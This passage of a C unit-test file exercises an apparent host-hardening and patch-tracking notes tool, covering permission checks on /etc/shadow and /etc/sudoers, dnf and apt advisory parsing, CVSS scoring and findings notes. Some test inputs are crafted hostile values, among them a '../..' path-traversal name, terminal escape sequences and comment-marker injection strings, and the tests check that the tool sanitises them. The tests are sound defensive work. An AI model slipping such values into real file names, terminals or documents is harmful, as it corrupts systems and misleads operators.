    CHECK(hd_state(&p, "key-files", "`/etc/shadow: 644 root root`, `/etc/sudoers: 440 bob root`, "
                   "`/etc/passwd: 646 root root`", "chmod g-wx,o-rwx /etc/shadow`, `sudo chown root /etc/sudoers`") ==
          HD_FAIL, "modes, and not a group that may");
    CHECK(hd_state(&p, "world-writable", "`/etc/x?y`, `/b`", NULL) == HD_FAIL, "files, their names made safe");
    CHECK(hd_state(&p, "no-owner", NULL, NULL) == HD_PASS, "no file without an owner");
    CHECK(hd_state(&p, "kernel", "`kernel.randomize_va_space = 0`", "`kernel.randomize_va_space = 2`") == HD_FAIL,
          "the kernel, and only what is wrong");
    CHECK(hd_state(&p, "redirects", "ipv4.conf.*.accept_redirects", "accept_redirects = 0") == HD_FAIL, "redirects");
    CHECK(hd_state(&p, "clock", NULL, "chronyd") == HD_FAIL && hd_state(&p, "logs-kept", NULL, "journal") == HD_FAIL &&
          hd_state(&p, "audit", NULL, "auditd") == HD_FAIL, "upkeep");
    CHECK(hd_state(&p, "open-databases", "`Redis on 0.0.0.0 redis-server, tcp 6379`", "127.0.0.1") == HD_FAIL &&
          hd_state(&p, "clear-text", "telnet", NULL) == HD_FAIL && hd_state(&p, "clear-text", "rsh", NULL) == -2,
          "ports, and a log server is not rsh");
    hd_judge(&p, NULL, &r);
    CHECK(r.lynis == 2 && r.warnings.len == 1 && !strcmp(r.warnings.items[0], "`No password ?set?` (AUTH-9308)") &&
          r.suggestions.len == 1 && !strcmp(r.suggestions.items[0], "`Harden ssh`: `X11 (YES to NO)` (SSH-7408)"),
          "Lynis (%s)", r.warnings.len ? r.warnings.items[0] : "");
    hd_free(&r);

    /* the part: open, fixed, back, ticked by hand, accepted */
    StrVec yes = {0};
    sv_push(&yes, xstrdup("audit"));
    Buf one = {0}, two = {0};
    hd_judge(&p, &yes, &r);
    CHECK(r.accepted == 1, "accepted (%d)", r.accepted);
    hd_part(&r, NULL, &yes, "2026-12-22 14:05", &one);
    CHECK(strstr(one.s, "- [ ] Keep the clock in step (`clock`, medium)\n  - Found: ") &&
          strstr(one.s, "Accepted here, so not to be fixed: `audit`.") && !strstr(one.s, "- [ ] Turn on auditing") &&
          strstr(one.s, "hardening index 63, 1 warning, 1 suggestion"), "the part (%s)", one.s);
    CHECK(hd_was_open(one.s, hd_check("clock", 5)) && !hd_was_open(one.s, hd_check("audit", 5)) &&
          !hd_was_open(NULL, 0), "what was open");
    hd_free(&r);
    ir_parts_free(&p);
    ir_make(&p, "id", "0\n\n");
    HD("system", RPM);
    HD("upkeep", "clock\tchronyd\nlogs\tjournal\naudit\trunning\n");
    hd_judge(&p, NULL, &r);
    hd_part(&r, one.s, NULL, "2026-12-23 09:00", &two);
    CHECK(strstr(two.s, "- [x] Keep the clock in step (`clock`, medium): fixed 2026-12-23\n") != NULL, "fixed (%s)", two.s);
    CHECK(strstr(two.s, "(`root-twins`, high): it could not be checked this time\n") != NULL, "open, and not known now");
    CHECK(!strstr(two.s, "Turn on auditing"), "what was never open is not told as fixed");
    one.len = 0;
    hd_part(&r, two.s, NULL, "2026-12-29 09:00", &one);
    CHECK(strstr(one.s, "(`clock`, medium): fixed 2026-12-23\n") != NULL, "the day it was fixed stays");
    hd_free(&r);
    ir_parts_free(&p);
    ir_make(&p, "id", "0\n\n");
    HD("system", RPM);
    HD("upkeep", "synced\tno\nlogs\tjournal\n");
    hd_judge(&p, NULL, &r);
    two.len = 0;
    hd_part(&r, one.s, NULL, "2026-12-30 09:00", &two);
    CHECK(strstr(two.s, "- [ ] Keep the clock in step (`clock`, medium): it is back\n") != NULL, "back again");
    one.len = 0;
    hd_part(&r, "- [x] Keep the clock in step (`clock`, medium)\n", NULL, "2026-12-30 09:00", &one);
    CHECK(strstr(one.s, "(`clock`, medium): it was ticked, but it is still so\n") != NULL, "ticked by hand");
    hd_free(&r);
    ir_parts_free(&p);
    buf_free(&one);
    buf_free(&two);
    sv_free(&yes);

    /* without root a pass is not known; a broken tool: nothing is */
    ir_make(&p, "id", "1000\n\n");
    HD("files", "");
    HD("access", "selinux\tEnforcing\n");
    CHECK(hd_state(&p, "world-writable", NULL, NULL) == HD_UNKNOWN &&
          hd_state(&p, "mandatory-access", NULL, NULL) == HD_PASS, "without root");
    ir_parts_free(&p);
    ir_make(&p, "id", "0\nawk\n");
    HD("files", "");
    hd_judge(&p, NULL, &r);
    CHECK(!strcmp(r.broken, "awk") && r.pass == 0 && r.unknown == n, "a broken tool");
    hd_free(&r);
    ir_parts_free(&p);

    /* a part of a note: put, replaced, what is around it kept */
    char *t = hosts_put_part("# h\n\nMine.\n\n", "harden", "Hardening", "a <!-- /cnotes:harden --> b\n");
    CHECK(!strcmp(t, "# h\n\nMine.\n\n<!-- cnotes:harden -->\n## Hardening\n\na <! -- /cnotes:harden --> b\n"
                     "<!-- /cnotes:harden -->\n"), "a part put, and not ended early (%s)", t);
    Buf after = {0};
    buf_adds(&after, t);
    buf_adds(&after, "\nAfter.\n");
    free(t);
    t = hosts_put_part(after.s, "harden", "Hardening", "new\n");
    CHECK(strstr(t, "Mine.\n\n<!-- cnotes:harden -->\n## Hardening\n\nnew\n<!-- /cnotes:harden -->\n\nAfter.\n") &&
          !strstr(t, "b\n"), "replaced in place (%s)", t);
    char *in = hosts_get_part(t, "harden");
    CHECK(in && !strcmp(in, "\n## Hardening\n\nnew\n") && !hosts_get_part(t, "other"), "read back");
    free(in);
    free(t);
    t = hosts_put_part("a\n<!-- cnotes:harden -->\n## Hardening\nold\n\nMine, after.\n", "harden", "Hardening", "new\n");
    CHECK(!strcmp(t, "a\n## Hardening\nold\n\nMine, after.\n\n<!-- cnotes:harden -->\n## Hardening\n\nnew\n"
                     "<!-- /cnotes:harden -->\n"), "its last line deleted: nothing is lost (%s)", t);
    free(t);
    buf_free(&after);
}

static void test_evidence(void)
{
    char h[65];
    ev_sha256_hex("abc", 3, h);
    CHECK(!strcmp(h, "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"),
          "sha256(abc) (%s)", h);
    ev_sha256_hex("", 0, h);
    CHECK(!strcmp(h, "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"),
          "sha256() (%s)", h);
    char big[1000];
    memset(big, 'a', sizeof big);           /* crosses the 64-byte block boundary many times */
    ev_sha256_hex(big, sizeof big, h);
    CHECK(!strcmp(h, "41edece42d63e8d9bf515a9ba6932e1c20cbc9f5a5d134645adb5db1b9737ea3"),
          "sha256(a*1000) (%s)", h);
    char dur[24];
    ev_duration(5, dur, sizeof dur);
    CHECK(!strcmp(dur, "5s"), "dur 5 (%s)", dur);
    ev_duration(64, dur, sizeof dur);
    CHECK(!strcmp(dur, "1m04s"), "dur 64 (%s)", dur);
    ev_duration(3725, dur, sizeof dur);
    CHECK(!strcmp(dur, "1h02m"), "dur 3725 (%s)", dur);
    ev_duration(-1, dur, sizeof dur);
    CHECK(!dur[0], "dur -1 empty");
    char v[40];
    ev_job_field("pid=12\nstate=running\nstate=done\n", "state", v, sizeof v);
    CHECK(!strcmp(v, "done"), "job field, last wins (%s)", v);
    ev_job_field("pid=12\n", "state", v, sizeof v);
    CHECK(!v[0], "job field missing");
}

/* What waits, from what a machine said: one piece is said again. */
static void pt_say(IrParts *p, const char *name, const char *text)
{
    for (size_t i = 0; i < p->len; i++)
        if (!strcmp(p->items[i].name, name)) {
            free(p->items[i].data);
            p->items[i].data = xstrdup(text);
            p->items[i].len = strlen(text);
            return;
        }
    ir_make(p, name, text);
}
#define PT(name, text) pt_say(&p, name, text "=ok\n")

static void test_patches(void)
{
    Buf s = {0};
    ir_script_of(pt_pieces(1), "tok", IR_SETUP, "installs nothing", PT_PIECE_MAX, 900, 1, &s);
    CHECK(strstr(s.s, "\npiece refresh '") && strstr(s.s, "\npiece dnf '"), "patches script, new lists first");
    s.len = 0;
    ir_script_of(pt_pieces(0), "tok", IR_SETUP, "installs nothing", PT_PIECE_MAX, 900, 1, &s);
    CHECK(!strstr(s.s, "piece refresh") && !strstr(s.s, "makecache") && !strstr(s.s, "apt-get -q update"),
          "patches script, without");
    s.len = 0;

    char up[24];
    CHECK(pt_cve("cve-2026-1234", up, sizeof up) && !strcmp(up, "CVE-2026-1234") && pt_cve("CVE-2026-1234567", up, sizeof up) &&
          !pt_cve("CVE-2026-123", up, sizeof up) && !pt_cve("CVE-2026-12a4", up, sizeof up) && !pt_cve("web01", up, sizeof up) &&
          !pt_cve("CVE-20266-1234", up, sizeof up), "a CVE's name");

    IrParts p = {0};
    Patches a, b;
    char w[900];
    pt_say(&p, "id", "0\n\n");
    pt_judge(&p, &a);
    pt_words(&a, w, sizeof w);
    CHECK(!a.known && strstr(w, "not known: what it said was cut short"), "nothing read (%s)", w);
    pt_free(&a);

    /* dnf: two kernels installed (the one put there last counts), an epoch,
     * a source package of another name, a severity in capitals */
    PT("rpm", "is kernel-core\t6.12.0-9.el10 kernel-6.12.0-9.el10.src.rpm 300\n"
              "is kernel-core\t6.12.0-1.el10 kernel-6.12.0-1.el10.src.rpm 100\n"
              "is libssl-x\t1:3.2.1-1.el10 openssl-3.2.1-1.el10.src.rpm 100\nis nosrc\t1-1 (none) 100\n");
    PT("dnf", "there\tyes\nrepos\t2\nadv RHSA-1:2 kernel-core-6.12.0-12.el10.x86_64\tIMPORTANT\n"
              "adv RHSA-1:3 libssl-x-1:3.2.2-1.el10.x86_64\tMedium\nadv RHSA-1:3 libssl-x-1:3.2.2-1.el10.i686\tMedium\n"
              "adv RHSA-1:4 nosrc-2-1.noarch\t\ncve RHSA-1:3\tCVE-2026-0002\n"
              "cve RHSA-1:3\tCVE-2026-0001\ncve RHSA-1:3\tnope\ncve RHSA-7\tCVE-2026-0007\nadv junk\tCritical\nadv RHSA-9 nodashes\tCritical\n"
              "to kernel-core\t6.12.0-12.el10 baseos\nto libssl-x\t1:3.2.2-1.el10 baseos\nto vim\t2 epel\nto vim-common\t2 epel\n"
              "can kernel-core\tyes\ncan vim\tyes\ncan vim-common\tyes\nto nano\t0:7-1 baseos\nany nano-0:7-1.x86_64\tyes\nany vim-1.x86_64\tyes\n");
    pt_judge(&p, &a);
    pt_words(&a, w, sizeof w);
    CHECK(a.known && a.len == 3 && !strcmp(w, "3 security updates wait (1 important, 1 moderate, 1 not rated), 3 others"),
          "dnf's (%s)", w);
    CHECK(a.len == 3 && !strcmp(a.items[0].source, "kernel") && !strcmp(a.items[0].from, "6.12.0-9.el10") &&
          !strcmp(a.items[0].to, "6.12.0-12.el10") && !a.items[0].held, "the newer kernel (%s)", a.items[0].from);
    CHECK(a.len == 3 && !strcmp(a.items[1].source, "openssl") && a.items[1].packages == 1 && a.items[1].held &&
          a.items[1].cves.len == 2 && !strcmp(a.items[1].cves.items[0], "CVE-2026-0001"), "by source, two architectures once, held");
    CHECK(a.silent_n == 2 && !strcmp(a.silent, "epel") && pt_unsure(&a), "updates without an advisory (%s)", a.silent);
    CHECK(pt_find(&a, "CVE-2026-0002") == &a.items[1] && !pt_find(&a, "CVE-2026-9999"), "who names a CVE");

    /* kept, and read back the same */
    snprintf(a.host, sizeof a.host, "web01");
    a.at = a.seen = 1798036353;
    pt_write(&a, &s);
    CHECK(pt_read(s.s, &b) == 0, "kept (%s)", s.s);
    Buf t = {0};
    pt_write(&b, &t);
    CHECK(!strcmp(s.s, t.s) && b.items[1].held && b.silent_n == 2, "and read back (%s)", t.s);
    CHECK(pt_read("# something\n", &(Patches){0}) != 0, "not one");
    CHECK(!pt_is_new(&a.items[0], &b) && pt_is_new(&a.items[0], NULL), "not new");
    free(b.items[0].advisories.items[0]);
    b.items[0].advisories.items[0] = xstrdup("RHSA-1:1");
    CHECK(pt_is_new(&a.items[0], &b), "another advisory for it: new");

    /* the part: rows, and what was open and is done */
    s.len = 0;
    pt_part(&a, "- [x] Install the security updates: done 2026-12-01\n", "2026-12-23 09:00", &s);
    CHECK(strstr(s.s, "- [ ] Install the security updates: `sudo dnf upgrade --security`\n") && !strstr(s.s, "[x]") &&
          strstr(s.s, "| important | kernel |") && strstr(s.s, "leaves it as it is: openssl.") &&
          strstr(s.s, "2 of the others have no advisory, so nobody says whether for security (from epel)."), "the part (%s)", s.s);
    PT("dnf", "there\tyes\nrepos\t2\nlooked\tyes\n");
    Patches none;
    pt_judge(&p, &none);
    CHECK(none.known && !none.len && !pt_unsure(&none), "none, and known");
    t.len = 0;
    pt_part(&none, s.s, "2026-12-24 09:00", &t);
    CHECK(strstr(t.s, "- [x] Install the security updates: done 2026-12-24\n") && !strstr(t.s, "|"), "done (%s)", t.s);
    s.len = 0;
    pt_part(&none, t.s, "2026-12-25 09:00", &s);
    CHECK(strstr(s.s, "done 2026-12-24\n"), "the day it was done stays (%s)", s.s);
    CHECK(pt_cmp(&a, &none) < 0 && pt_cmp(&none, &a) > 0, "the worst first");

    /* not known now: what waited, and since when */
    PT("dnf", "there\tyes\nrepos\t2\nproblem\tError: |no| `mirror`\x1b[2J\n");
    Patches lost;
    pt_judge(&p, &lost);
    CHECK(!lost.known && pt_cmp(&lost, &none) < 0 && !strpbrk(lost.problem, "|`\x1b"), "not known (%s)", lost.problem);
    pt_keep(&lost, &a);
    pt_words(&lost, w, sizeof w);
    CHECK(lost.len == 3 && !a.len && lost.seen == 1798036353 && strstr(w, "; on 2026-12-23 3 security updates waited"), "kept (%s)", w);
    s.len = 0;
    pt_part(&lost, "- [ ] Install the security updates: `x`\n", "2026-12-24 09:00", &s);
    CHECK(strstr(s.s, "- [ ] Install the security updates: `x`\n") && strstr(s.s, "| kernel |"), "still open (%s)", s.s);
    pt_free(&lost);
    pt_free(&none);
    pt_free(&a);
    pt_free(&b);

    /* nothing, and why that is not none */
    static const struct { const char *dnf, *why; } not[] = {
        { "there\tyes\nrepos\t0\n=ok\n", "no repositories turned on" },
        { "there\tyes\n=ok\n", "no repositories turned on" },
        { "there\tyes\nrepos\t2\nskipped epel\t\nskipped a, b\t\n=ok\n", "could not read epel, a, b" },
        { "there\tyes\nrepos\t1\nlooked\tyes\nto vim\t2 x\n=ok\n", "1 update waits without an advisory" },
        { "there\tyes\nrepos\t1\n=ok\n", "repoquery did not work" },
        { "there\tno\n=ok\n", "neither dnf nor apt" },
        { "there\tyes\nrepos\t1\n", "cut short" },
    };
    for (size_t i = 0; i < sizeof not / sizeof not[0]; i++) {
        pt_say(&p, "dnf", not[i].dnf);
        PT("apt", "there\tno\n");
        pt_judge(&p, &a);
        CHECK(!a.known && strstr(a.problem, not[i].why), "not none: %s (%s)", not[i].why, a.problem);
        pt_free(&a);
    }

    /* a restart: a newer kernel, a library, or it cannot be told */
    PT("dnf", "there\tyes\nrepos\t1\nlooked\tyes\n");
    PT("running", "kernel\t6.12.0-1\nnewer\t6.12.0-9\nsince glibc\tyes\n");
    pt_judge(&p, &a);
    CHECK(a.running && strstr(a.reboot, "kernel 6.12.0-9 is installed, but 6.12.0-1 still runs"), "a kernel (%s)", a.reboot);
    pt_free(&a);
    PT("running", "kernel\t6.12.0-1\nsince glibc\tyes\nsince systemd\tyes\n");
    pt_judge(&p, &a);
    CHECK(!strncmp(a.reboot, "glibc, systemd changed since it started", 39), "a library (%s)", a.reboot);
    pt_free(&a);
    PT("running", "guest\tlxc\nsince glibc\tyes\n");
    pt_judge(&p, &a);
    CHECK(a.running && !a.reboot[0], "a container");
    pt_free(&a);
    pt_say(&p, "running", "kernel\t6.12.0-1\n");
    pt_judge(&p, &a);
    s.len = 0;
    pt_part(&a, "- [ ] Restart it: x\n", "2026-12-24 09:00", &s);
    CHECK(!a.running && strstr(s.s, "- [ ] Restart it: x\n"), "not read: not done (%s)", s.s);
    pt_free(&a);

    /* apt: the CVEs of the same update, if its changelog is out of reach now */
    PT("dnf", "there\tno\n");
    PT("apt", "there\tyes\nage\t60\nto curl\t8-17 8-16\nto libcurl4\t8-17 8-16\nto nano\t2 1\nsec curl\tcurl\nsec libcurl4\tcurl\n"
              "cve curl\tCVE-2026-1438\nheld libcurl4\tyes\n");
    pt_judge(&p, &a);
    pt_words(&a, w, sizeof w);
    CHECK(a.known && a.len == 1 && a.items[0].packages == 2 && a.items[0].held && !a.no_cves &&
          !strcmp(w, "1 security update waits, 1 other"), "apt's (%s)", w);
    PT("apt", "there\tyes\nage\t60\nto curl\t8-17 8-16\nsec curl\tcurl\n");
    pt_judge(&p, &b);
    CHECK(b.no_cves, "no CVE");
    pt_keep(&b, &a);
    CHECK(!b.no_cves && b.items[0].cves.len == 1 && a.items[0].cves.len == 1, "kept from before");
    pt_free(&b);
    PT("apt", "there\tyes\nage\t60\nto curl\t8-18 8-16\nsec curl\tcurl\n");
    pt_judge(&p, &b);
    pt_keep(&b, &a);
    CHECK(b.no_cves && !b.items[0].cves.len, "not for another version");
    pt_free(&b);
    PT("apt", "there\tyes\nage\t2592000\n");
    pt_judge(&p, &b);
    CHECK(!b.known && strstr(b.problem, "30 days old"), "old lists (%s)", b.problem);
    pt_free(&b);
    pt_free(&a);
    ir_parts_free(&p);
    buf_free(&s);
    buf_free(&t);
}

/* ------------------------------------------------------- cvss, xml, findings */

static void test_cvss(void)
{
    /* (scores by FIRST's own calculator and Red Hat's library) */
    static const struct { const char *v; int base, score; } T[] = {
        { "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H", 100, 100 },
        { "CVSS:3.1/AV:L/AC:H/PR:H/UI:R/S:U/C:L/I:N/A:N", 18, 18 },
        { "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:N", 0, 0 },
        { "CVSS:3.0/AV:N/AC:H/PR:L/UI:N/S:C/C:H/I:L/A:L/MS:U/MC:L", 77, 50 },
        { "CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:C/C:H/I:H/A:H/CR:H/IR:H/AR:H/MC:H/MI:H", 85, 86 },
        { "CVSS:3.0/AV:A/AC:H/PR:L/UI:N/S:C/C:H/I:H/A:N/CR:H/IR:H/MAV:N/E:H/RL:U/RC:R", 77, 82 },
        { "CVSS:3.1/AV:P/AC:H/PR:H/UI:R/S:C/C:L/I:L/A:L/E:U/RL:O/RC:U", 43, 35 },
        { "CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H", 100, 100 },
        { "CVSS:4.0/AV:P/AC:H/AT:P/PR:H/UI:A/VC:L/VI:N/VA:N/SC:N/SI:N/SA:N", 10, 10 },
        { "CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:N/SC:N/SI:N/SA:N", 0, 0 },
        { "CVSS:4.0/AV:L/AC:L/AT:P/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N/E:P", 64, 64 },
        { "CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:P/VC:L/VI:H/VA:L/SC:L/SI:L/SA:N/MSI:S/CR:L/IR:M", 86, 86 },
        { "CVSS:4.0/AV:A/AC:H/AT:N/PR:N/UI:P/VC:H/VI:L/VA:N/SC:H/SI:N/SA:N/E:U/U:Red", 37, 37 },
    };
    CvssScore s;
    char err[200];
    for (size_t i = 0; i < sizeof T / sizeof T[0]; i++) {
        int rc = cvss_score(T[i].v, &s, err, sizeof err);
        CHECK(rc == 0 && s.base == T[i].base && s.score == T[i].score, "%s: %d %d", T[i].v, s.base, s.score);
    }
    CHECK(cvss_score("av:n/ac:l/pr:n/ui:n/s:u/c:h/i:h/a:h", &s, err, sizeof err) == 0 && s.version == 31 && s.score == 98,
          "a vector without its version, in small letters");
    CHECK(cvss_score("AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N", &s, err, sizeof err) == 0 && s.version == 40,
          "  4.0 by its own metrics");
    static const char *const BAD[] = { "", "CVSS:3.1", "CVSS:3.1/", "CVSS:2.0/AV:N", "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H",
        "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H/A:H", "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:HH", "AV", "AV:", "/", ":",
        "CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:R/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N", "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H/E:POC" };
    for (size_t i = 0; i < sizeof BAD / sizeof BAD[0]; i++) {
        err[0] = '\0';
        CHECK(cvss_score(BAD[i], &s, err, sizeof err) == -1 && err[0], "not a vector: '%s'", BAD[i]);
    }
    CHECK(!strcmp(cvss_severity(90), "critical") && !strcmp(cvss_severity(89), "high") && !strcmp(cvss_severity(69), "medium") &&
          !strcmp(cvss_severity(39), "low") && !strcmp(cvss_severity(0), "none"), "the severities' edges");
    CHECK(cvss_value("AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", "PR") == 'N' && !cvss_value("AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", "MPR"),
          "a metric's value");
}

static void test_xml(void)
{
    const char *x = "<?xml version='1.0'?><!-- <a> --><!DOCTYPE q [ <!ELEMENT a> ]><r><![CDATA[<b n=\"no\">]]>"
                    "<a n=\"it's &lt;1&gt; &quot;x&quot;\" m='say \"y\"'/><p>one <b>two</b> &amp;<![CDATA[ <c> & \x1b[31m]]></p ><q>cut";
    const char *end = x + strlen(x);
    XmlTag t;
    int n = 0;
    for (const char *p = x; xml_next(p, end, &t); p = t.after)
        if (xml_is(&t, "a")) {
            char *v = xml_attr(&t, "n"), *m = xml_attr(&t, "m"), *no = xml_attr(&t, "o");
            CHECK(v && !strcmp(v, "it's <1> \"x\"") && m && !strcmp(m, "say \"y\"") && !no && t.self, "attributes: %s", v ? v : "");
            free(v);
            free(m);
            n++;
        } else if (xml_is(&t, "p") && !t.close) {
            const char *after;
            char *b = xml_body(t.after, end, "p", &after);
            CHECK(!strcmp(b, "one two & <c> & [31m") && !strncmp(after, "<q>", 3), "a body: '%s'", b);
            free(b);
        } else if (xml_is(&t, "b") && !t.close) {
            n += 10;                        /* the one in <p>, not the one in CDATA */
        } else if (xml_is(&t, "q")) {
            char *b = xml_body(t.after, end, "q", NULL);
            CHECK(!strcmp(b, "cut"), "a body cut short: '%s'", b);
            free(b);
        }
    CHECK(n == 11, "the tags there are (%d)", n);
}

static void note_of(Note *n, const char *rel, const char *text)
{
    memset(n, 0, sizeof *n);
    n->rel = xstrdup(rel);
    const char *slash = strrchr(rel, '/');
    n->title = xstrdup(slash ? slash + 1 : rel);
    n->text = xstrdup(text);
    meta_parse(n);
}

static void note_done(Note *n)
{
    free(n->rel);
    free(n->title);
    free(n->text);
    sv_free(&n->tags);
    sv_free(&n->aliases);
    props_free(&n->props);
}

#define SAYS(call, want, what) do { char *got_ = call; \
        CHECK(!strcmp(got_, want), "%s: '%s'", what, got_); free(got_); } while (0)

static void test_findings(void)
{
    CHECK(fd_natural("10.0.0.9", "10.0.0.10") < 0 && fd_natural("web2", "Web10") < 0 && fd_natural("a", "A") == 0 &&
          fd_natural("web01", "web1") == 0 && fd_natural("web1", "web1a") < 0, "natural order");
    CHECK(fd_number("F-012") == 12 && fd_number("f-3") == 3 && fd_number("7") == 7 && fd_number("F-") == -1 && fd_number("F-1 x") == -1 &&
          fd_number("web01") == -1, "a finding's number");
    CHECK(fd_level_parse("HIGH") == FD_HIGH && fd_level_parse("important") == FD_HIGH && fd_level_parse("not rated") == FD_UNRATED &&
          fd_level_parse("False positive") == -1 && fd_level_parse("") == -1, "severities");
    SAYS(fd_file_name("F-001", "a/b: \"c\" <d> [[e]] #f | 100%"), "F-001 a b c d e f 100", "a file's name");
    SAYS(fd_file_name("F-002", "../.."), "F-002", "  with nothing left but its number");
    SAYS(fd_words("# a\n\n\n- [ ] b\n`c` **d** _e_ <f> < 3 #g\n  1. h\n> i\n<!-- cnotes:where -->\n[[j]] ![k](l)"),
         "\\# a\n\n- \\[ ] b\n\\`c\\` \\**d\\** _e_ \\<f> < 3 \\#g\n1. h\n\\> i\n\\<! -- cnotes:where -->\n\\[\\[j]] !\\[k](l)", "words only");
    SAYS(fd_words_line("  a\r\n\tb\x1b[1m  c ", 100), "a b \\[1m c", "one line");
    SAYS(fd_words_line("caf\xc3\xa9s and more", 7), "caf...", "  cut between characters");
    SAYS(fd_code("a`b", 10), "`a'b`", "code");
    SAYS(fd_key("nuclei", "a b,c]:#/\xc3\xa9"), "nuclei/a-b-c----\xc3\xa9", "a key");

    int words = 0;
    for (int k = 0; HD_CHECKS[k].id; k++) {
        const char *t = NULL, *a = NULL;
        int has = fd_harden_words(HD_CHECKS[k].id, &t, &a);
        CHECK(has && t[0] && a[0], "harden's %s has words for a report", HD_CHECKS[k].id);
        words += has;
    }
    CHECK(words >= 20, "all of them (%d)", words);

    /* a note made, read, and met by the next collection */
    FdFounds fs = {0};
    FdFound *f = fd_found(&fs, "t/x", "A <b> | title", FD_HIGH, "a tool");
    CHECK(fd_found(&fs, "t/x", "again", FD_LOW, "b") == f && fs.len == 1, "one for each key");
    f->about = xstrdup("Why.");
    FdPlace *x = fd_place(&f->places, "web10", "443/tcp", FD_OPEN, "2026-01-02 03:04", "a | b");
    x->fix = xstrdup("do `this`");
    x = fd_place(&f->places, "web9", "", FD_OPEN, "2026-01-02 03:04", "c");
    x->link = xstrdup("[[hosts/web9|web9]]");
    x->fix = xstrdup("do `that`");
    fd_place(&f->places, "gone", "", FD_FIXED, "2026-01-02 03:04", "");
    sv_push(&f->refs, xstrdup("CVE-2026-1"));
    sv_push(&f->files, xstrdup("`evidence/t/a`, SHA-256 `1`"));
    char *text = fd_note("F-001", f, "2026-01-03 00:00");
    Note n;
    note_of(&n, "findings/F-001 A", text);
    Finding g;
    fd_read(&n, &g);
    CHECK(fd_is(&n) && !strcmp(g.id, "F-001") && !strcmp(g.title, "A <b> | title") && g.level == FD_HIGH && g.tool_level == FD_HIGH &&
          g.state == FD_OPEN && g.score == -1 && g.keys.len == 1 && !strcmp(g.keys.items[0], "t/x") && !strcmp(g.found, "2026-01-03"),
          "read back: '%s' '%s'", g.title, g.found);
    CHECK(g.places.len == 2 && !strcmp(g.places.items[0].host, "web9") && !strcmp(g.places.items[0].link, "[[hosts/web9|web9]]") &&
          !strcmp(g.places.items[1].where, "443/tcp") && !strcmp(g.places.items[1].what, "a | b") &&
          !strcmp(g.places.items[1].seen, "2026-01-02 03:04"), "  its places, in order (%zu)", g.places.len);
    CHECK(strstr(text, "- On web9: do `that`\n- On web10: do `this`\n") || strstr(text, "- On web10: do `this`\n- On web9: do `that`\n"),
          "  what to do on which: %s", text);
    FdChange ch;
    char *same = fd_merge(text, &g, f, &ch);
    CHECK(!strcmp(same, text) && !ch.added && !ch.fixed && !ch.back, "the same again: nothing changes");
    free(same);
    f->places.items[1].state = FD_FIXED;    /* web9 */
    snprintf(f->places.items[1].seen, 20, "2026-01-05 00:00");
    f->level = FD_CRITICAL;
    x = fd_place(&f->places, "new", "", FD_OPEN, "2026-01-05 00:00", "");
    x->fix = xstrdup("do `this`");
    char *next = fd_merge(text, &g, f, &ch);
    CHECK(ch.added == 1 && ch.fixed == 1 && strstr(next, "| fixed 2026-01-05 00:00 |") && strstr(next, "| new |  | open |") &&
          strstr(next, "\nseverity: critical\n") && !strstr(next, "- On new"), "one more, one fixed, rated anew: %s", next);
    free(next);
    g.tool_level = -1;                      /* somebody has rated it */
    next = fd_merge(text, &g, f, &ch);
    CHECK(strstr(next, "\nseverity: high\n") != NULL, "  not over somebody's own rating");
    free(next);
    char *none = fd_set_state(text, &g, "nobody", FD_FIXED, "", "2026-01-06 00:00");
    CHECK(!none, "a host it is not on");
    next = fd_set_state(text, &g, NULL, FD_ACCEPTED, "# why\nnot", "2026-01-06 00:00");
    CHECK(strstr(next, "\nstatus: accepted\n") && strstr(next, "\n## Decided\n\n- 2026-01-06 00:00, accepted: \\# why not\n") &&
          !strstr(next, "| open |"), "accepted, and why: %s", next);
    free(next);
    fd_free(&g);
    note_done(&n);
    free(text);
    fd_founds_free(&fs);

    /* places written by hand, or badly */
    note_of(&n, "findings/x", "---\nstatus: nonsense\nseverity: CVSS\ncvss: AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H\n---\ntext\n"
                              "<!-- cnotes:where -->\n| h |\n|---|\n| a\n| [[b/c]] | x | FIXED 2026-01-01 | |\n|\n||||||\n| d | `e` | weird | soon | f | g |\n");
    fd_read(&n, &g);
    CHECK(!g.id[0] && !strcmp(g.title, "x") && g.places.len == 3 && g.score == 98 && g.level == FD_CRITICAL && g.state == FD_OPEN,
          "a note by hand: %zu places, %s", g.places.len, g.title);
    CHECK(g.places.len == 3 && !strcmp(g.places.items[1].host, "c") && g.places.items[1].state == FD_FIXED &&
          !strcmp(g.places.items[1].since, "2026-01-01") && !strcmp(g.places.items[2].where, "e") && !g.places.items[2].seen[0], "  each as far as it goes");
    fd_free(&g);
    note_done(&n);
    note_of(&n, "findings/README", "# Findings\n");
    CHECK(!fd_is(&n), "the folder's README is none");
    note_done(&n);

    SAYS(fd_section_add("# t\n\n## A\n\n```\n## B\n```\n\n## B\n\n- one\n\n## C\n", "B", "- two"),
         "# t\n\n## A\n\n```\n## B\n```\n\n## B\n\n- one\n- two\n\n## C\n", "a line under its heading, not one in code");
    SAYS(fd_section_add("# t\n\n## B\n\n## C\n", "B", "- two"), "# t\n\n## B\n\n- two\n\n## C\n", "  the first there");
    SAYS(fd_section_add("# t\n", "B", "- two"), "# t\n\n## B\n\n- two\n", "  the heading made");

    Buf b = {0};
